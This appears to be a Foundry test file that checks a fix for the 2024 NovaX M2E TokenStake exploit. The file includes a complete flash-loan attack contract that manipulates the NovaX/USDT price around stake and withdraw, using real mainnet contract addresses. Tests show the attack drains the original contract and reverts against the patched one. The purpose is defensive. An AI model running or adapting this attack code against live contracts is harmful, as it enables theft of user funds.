// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NovaX M2E TokenStake (Aug 2024) stake/withdraw sandwich.
//
// The fix (patch/fix.diff): TokenStake.withdraw() pays back the staked token amount
// (`totalValueStake`) instead of converting the stored USD value (`totalValueStakeUsd`)
// back into tokens at the current spot price of the NovaX/USDT pair. The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-08-NovaXM2E_exp --match-path test/NovaXM2E_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakePairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPancakeRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ITokenStakeLike {
    struct StakedToken {
        uint256 stakeId;
        uint256 poolId;
        address userAddress;
        uint256 startTime;
        uint256 unlockTime;
        uint256 lastClaimTime;
        uint256 totalValueStake;
        uint256 totalValueStakeUsd;
        uint256 totalValueClaimed;
        uint256 totalValueClaimedUsd;
        bool isWithdraw;
    }

    function stakeIndex() external returns (uint256);
    function stake(uint256 _poolId, uint256 _stakeValue) external;
    function withdraw(uint256 _stakeId) external;
    function getStakedToken(uint256 _stakeId) external view returns (StakedToken memory);
}

IPancakeRouterLike constant ROUTER = IPancakeRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPancakePairLike constant FLASH_PAIR = IPancakePairLike(0x7EFaEf62fDdCCa950418312c6C91Aef321375A00);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant NOVAX = IERC20Like(0xB800AFf8391aBACDEb0199AB9CeBF63771FcF491);
ITokenStakeLike constant TOKEN_STAKE = ITokenStakeLike(0x55C9EEbd368873494C7d06A4900E8F5674B11bD2);

/// The DeFiHackLabs attack from test/NovaXM2E_exp.sol (testExploit + pancakeCall), moved
/// into its own contract so it can run against both versions. Same calls, same constants;
/// it is also the attack the EVM Playground replays.
contract NovaXM2EAttacker {
    uint256 internal swapamount;

    function run() external {
        swapamount = 500_000 ether;
        FLASH_PAIR.swap(swapamount, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        swap_token_to_token(address(USDT), address(NOVAX), USDT.balanceOf(address(this)));
        NOVAX.approve(address(TOKEN_STAKE), NOVAX.balanceOf(address(this)));
        TOKEN_STAKE.stake(0, NOVAX.balanceOf(address(this)) / 2);
        swap_token_to_token(address(NOVAX), address(USDT), NOVAX.balanceOf(address(this)));
        uint256 stakeIndex = TOKEN_STAKE.stakeIndex();
        TOKEN_STAKE.withdraw(stakeIndex);
        swap_token_to_token(address(NOVAX), address(USDT), NOVAX.balanceOf(address(this)));
        USDT.transfer(address(FLASH_PAIR), swapamount * 10_000 / 9975 + 1000);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20Like(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract NovaXM2EPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x55c9eebd368873494c7d06a4900e8f5674b11bd2.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 41_116_210);
        vm.label(address(TOKEN_STAKE), "TokenStake");
        vm.label(address(NOVAX), "NovaX");
        vm.label(address(USDT), "USDT");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(TOKEN_STAKE), code);
    }

    /// Control: on the original code the sandwich drains TokenStake's NovaX for ~25,223 USDT.
    function test_vulnerable_exploitDrainsStakeReserves() public {
        uint256 stakeNovaxBefore = NOVAX.balanceOf(address(TOKEN_STAKE));
        NovaXM2EAttacker attacker = new NovaXM2EAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        uint256 stakeNovaxAfter = NOVAX.balanceOf(address(TOKEN_STAKE));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: TokenStake NovaX lost", stakeNovaxBefore - stakeNovaxAfter, 18);
        assertGt(profit, 25_000 ether, "vulnerable TokenStake should be drained");
        assertLt(stakeNovaxAfter, stakeNovaxBefore, "TokenStake paid out more NovaX than it took in");
    }

    /// The patched contract: withdraw returns only the staked NovaX, the attack cannot repay its
    /// flash swap and the whole transaction reverts; TokenStake keeps its NovaX.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stakeNovaxBefore = NOVAX.balanceOf(address(TOKEN_STAKE));
        uint256 stakeIndexBefore = TOKEN_STAKE.stakeIndex();
        NovaXM2EAttacker attacker = new NovaXM2EAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: TokenStake NovaX before", stakeNovaxBefore, 18);
        emit log_named_decimal_uint("patched: TokenStake NovaX after", NOVAX.balanceOf(address(TOKEN_STAKE)), 18);
        assertEq(NOVAX.balanceOf(address(TOKEN_STAKE)), stakeNovaxBefore, "TokenStake keeps its NovaX");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(TOKEN_STAKE.stakeIndex(), stakeIndexBefore, "the attack's stake was rolled back");
    }

    /// Even when the attack's sandwich steps are run without the flash loan (so nothing reverts),
    /// the patched withdraw returns exactly the NovaX that was staked, however the price moved.
    function test_patched_withdrawReturnsStakedTokensAfterPriceMove() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address whale = makeAddr("whale");
        uint256 amount = 1_000 ether;
        deal(address(NOVAX), alice, amount);
        deal(address(USDT), whale, 100_000 ether);

        vm.startPrank(alice);
        NOVAX.approve(address(TOKEN_STAKE), amount);
        TOKEN_STAKE.stake(0, amount);
        uint256 id = TOKEN_STAKE.stakeIndex();
        vm.stopPrank();
        ITokenStakeLike.StakedToken memory s = TOKEN_STAKE.getStakedToken(id);
        assertEq(s.userAddress, alice);
        assertEq(s.totalValueStake, amount, "stake recorded");

        // Someone moves the NovaX/USDT price after the stake (buys NovaX with 100k USDT).
        vm.startPrank(whale);
        USDT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(NOVAX);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100_000 ether, 0, path, whale, block.timestamp);
        vm.stopPrank();

        uint256 aliceBefore = NOVAX.balanceOf(alice);
        vm.prank(alice);
        TOKEN_STAKE.withdraw(id);
        uint256 received = NOVAX.balanceOf(alice) - aliceBefore;
        emit log_named_decimal_uint("patched: alice staked", amount, 18);
        emit log_named_decimal_uint("patched: alice withdrew", received, 18);
        assertEq(received, amount, "withdraw returns the staked NovaX");
        assertTrue(TOKEN_STAKE.getStakedToken(id).isWithdraw, "stake closed");

        vm.prank(alice);
        vm.expectRevert(bytes("TS:W"));
        TOKEN_STAKE.withdraw(id);
    }
}
